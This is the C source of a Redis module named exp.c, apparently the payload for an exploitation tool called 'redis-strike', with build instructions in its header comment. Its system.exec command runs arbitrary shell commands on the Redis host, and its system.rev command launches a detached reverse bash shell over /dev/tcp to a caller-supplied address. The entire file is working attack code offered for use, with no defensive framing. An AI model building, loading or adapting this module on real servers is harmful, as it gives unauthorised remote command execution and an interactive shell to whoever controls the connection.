/*
 * exp.c — Redis module used by redis-strike.
 *
 * Registers:
 *   system.exec <command>   run a shell command, return stdout+stderr
 *   system.rev  <ip> <port> fire a reverse bash shell, return immediately
 *
 * Build (redis-strike does this automatically):
 *   gcc -fPIC -shared -O2 -Wall -Wextra -o exp.so exp.c
 *
 * The module relies on Redis exporting its module API symbols. Any stock
 * linux redis-server build does; Debian/Ubuntu package builds included
 * (symbols live in the executable even though nm -D filters them oddly).
 */
#include "redismodule.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <fcntl.h>

#define EXEC_MAX_OUT (1024 * 1024)

static int cmd_exec(RedisModuleCtx *ctx, RedisModuleString **argv, int argc) {
    if (argc < 2) {
        return RedisModule_WrongArity(ctx);
    }

    size_t cmd_len = 0;
    const char *cmd = RedisModule_StringPtrLen(argv[1], &cmd_len);

    char *full = malloc(cmd_len + 1);
    if (!full) {
        return RedisModule_ReplyWithError(ctx, "ERR out of memory");
    }
    memcpy(full, cmd, cmd_len);
    full[cmd_len] = '\0';

    FILE *fp = popen(full, "r");
    free(full);
    if (!fp) {
        return RedisModule_ReplyWithError(ctx, "ERR popen failed");
    }

    char *out = malloc(EXEC_MAX_OUT + 1);
    if (!out) {
        pclose(fp);
        return RedisModule_ReplyWithError(ctx, "ERR out of memory");
    }

    size_t used = fread(out, 1, EXEC_MAX_OUT, fp);
    out[used] = '\0';
    pclose(fp);

    int rc = RedisModule_ReplyWithStringBuffer(ctx, out, used);
    free(out);
    return rc;
}

static int cmd_rev(RedisModuleCtx *ctx, RedisModuleString **argv, int argc) {
    if (argc < 3) {
        return RedisModule_WrongArity(ctx);
    }

    size_t ip_len = 0, port_len = 0;
    const char *ip = RedisModule_StringPtrLen(argv[1], &ip_len);
    const char *port = RedisModule_StringPtrLen(argv[2], &port_len);

    /* Both values end up inside a single-quoted shell word: reject anything
     * that could break out instead of trying to escape it. */
    for (size_t i = 0; i < ip_len; i++) {
        char c = ip[i];
        if (!(c == '.' || c == ':' || (c >= '0' && c <= '9') ||
              (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || c == '-')) {
            return RedisModule_ReplyWithError(ctx, "ERR bad ip");
        }
    }
    for (size_t i = 0; i < port_len; i++) {
        if (port[i] < '0' || port[i] > '9') {
            return RedisModule_ReplyWithError(ctx, "ERR bad port");
        }
    }

    char cmd[512];
    snprintf(cmd, sizeof(cmd),
             "setsid bash -c 'bash -i >& /dev/tcp/%.*s/%.*s 0>&1' "
             ">/dev/null 2>&1 &",
             (int)ip_len, ip, (int)port_len, port);

    int rc = system(cmd);
    (void)rc;
    return RedisModule_ReplyWithSimpleString(ctx, "OK");
}

int RedisModule_OnLoad(RedisModuleCtx *ctx, RedisModuleString **argv, int argc) {
    (void)argv;
    (void)argc;

    if (RedisModule_Init(ctx, "system", 1, REDISMODULE_APIVER_1) == REDISMODULE_ERR) {
        return REDISMODULE_ERR;
    }

    if (RedisModule_CreateCommand(ctx, "system.exec", cmd_exec,
                                  "write", 0, 0, 0) == REDISMODULE_ERR) {
        return REDISMODULE_ERR;
    }
    if (RedisModule_CreateCommand(ctx, "system.rev", cmd_rev,
                                  "write", 0, 0, 0) == REDISMODULE_ERR) {
        return REDISMODULE_ERR;
    }

    return REDISMODULE_OK;
}
